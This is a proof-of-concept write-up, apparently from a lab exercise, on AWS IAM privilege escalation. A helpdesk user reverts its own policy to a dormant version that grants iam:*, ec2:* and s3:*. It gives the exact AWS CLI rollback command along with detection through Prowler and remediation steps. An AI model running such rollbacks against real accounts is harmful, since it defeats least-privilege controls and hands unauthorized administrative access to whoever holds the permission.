# PoC: Privilege Escalation via Stale IAM Policy Version Rollback

## Summary
The managed policy `ver1-helpdeskP`, attached to the `ex-helpdesk` user,
originally granted broad `iam:*`, `ec2:*`, and `s3:*` access (Version 1).
This was later tightened to a scoped version (Version 2: `ec2:DescribeInstances`,
`s3:ListBucket`) and set as the active default. However, Version 1 was never
deleted — IAM retains up to 5 historical versions of a customer-managed
policy — and `ex-helpdesk` was separately granted `iam:SetDefaultPolicyVersion`
on this policy's ARN. This allowed `ex-helpdesk` to silently revert its own
enforced permissions back to the old, broad version at any time, with no new
policy content created — just a pointer switched back to a dormant but
still-valid state.

## Environment
- User: `ex-helpdesk`
- Policy: `ver1-helpdeskP` (customer-managed)
- Version 1 (dormant): `iam:*`, `ec2:*`, `s3:*` on `Resource: "*"`
- Version 2 (default at baseline): `ec2:DescribeInstances`, `s3:ListBucket`
- Injected vulnerability: `iam:SetDefaultPolicyVersion` + `iam:ListPolicyVersions`
  scoped to `ver1-helpdeskP`'s ARN, granted via a separate inline policy

## Attack steps

**1. Confirm baseline — scoped access only, IAM should be denied:**
```
aws sts get-caller-identity --profile ex-helpdesk
aws iam list-users --profile ex-helpdesk
```

**Result:** `AccessDenied` — confirms Version 2 (scoped) is currently
enforced, with no IAM read access at all.

![Baseline AccessDenied before attack](../poc-ss/accessdenied.png)

**2. Run the attack — roll back to the dormant broad version:**
aws iam set-default-policy-version --policy-arn arn:aws:iam::<ACCOUNT_ID>:policy/ver1-helpdeskP --version-id v1 --profile ex-helpdesk

No output on success — the command silently flips the active version.

**3. Verify the rollback independently via the admin account:**

aws iam get-policy --policy-arn arn:aws:iam::<ACCOUNT_ID>:policy/ver1-helpdeskP --profile admin-k

**Result:**
```json
{
    "Policy": {
        "PolicyName": "ver1-helpdeskP",
        "DefaultVersionId": "v1",
        ...
    }
}
```
Confirms the rollback succeeded account-wide, not just from `ex-helpdesk`'s
own point of view.

![DefaultVersionId confirmed as v1](../poc-ss/versionconfirmed.png)

**4. Prove the broad access is now real — same command as Step 1, now succeeds:**
aws iam list-users --profile ex-helpdesk

**Result:** succeeds, listing every IAM user in the account — a command
that was explicitly denied moments earlier, with zero new permissions
granted and zero new policies created. Only the active version pointer
changed.

## Impact
`ex-helpdesk`, a support account intended only for read-only EC2/S3 access,
regained full `iam:*`, `ec2:*`, `s3:*` permissions — including the ability
to enumerate every IAM user in the account — through a single API call that
created no new resources and modified no policy content. A security review
inspecting only the "current" policy document (Version 2) would see nothing
alarming; the risk was entirely in the unreviewed, dormant historical
version.

## Detection
This vulnerability was detected using **Prowler**, an open-source AWS
security auditing tool. Running Prowler's `iam_policy_allows_privilege_escalation`
check against the account flagged `ver1-helpdeskP` directly, listing the
exact dangerous actions it found inside the policy — including
`iam:SetDefaultPolicyVersion`, `iam:PassRole`, `iam:CreatePolicyVersion`,
`iam:AttachUserPolicy`, and the broad `iam:*` itself. This is an automated,
tool-driven confirmation that the policy contains a genuine privilege
escalation path, rather than relying on manual inspection to spot it.

Prowler rated the finding **High severity** and mapped it to the
**ASD Essential Eight** compliance framework under its "apply least
privilege" recommendation — reflecting that this is a recognized,
industry-standard risk category, not a project-specific contrivance.

![Prowler finding for ver1-helpdeskP](../poc-ss/prowlerexh.png)

## Remediation
Two complementary fixes:

**1. Remove the dangerous permission** — `iam:SetDefaultPolicyVersion`
should not be granted to non-administrative identities at all:
```json
{
  "Sid": "AllowVersionRollback",
  "Effect": "Allow",
  "Action": "iam:SetDefaultPolicyVersion",
  "Resource": "arn:aws:iam::<ACCOUNT_ID>:policy/ver1-helpdeskP"
}
```
should simply be removed from `ex-helpdesk`'s permissions.

**2. Delete stale policy versions as routine hygiene** — once a policy is
tightened and verified working, old versions should be explicitly deleted
rather than left dormant:
aws iam delete-policy-version --policy-arn arn:aws:iam::<ACCOUNT_ID>:policy/ver1-helpdeskP --version-id v1 --profile admin-k
This permanently removes the broad version, so even if the rollback
permission were mistakenly re-granted in the future, there would be
nothing dangerous left to roll back to.
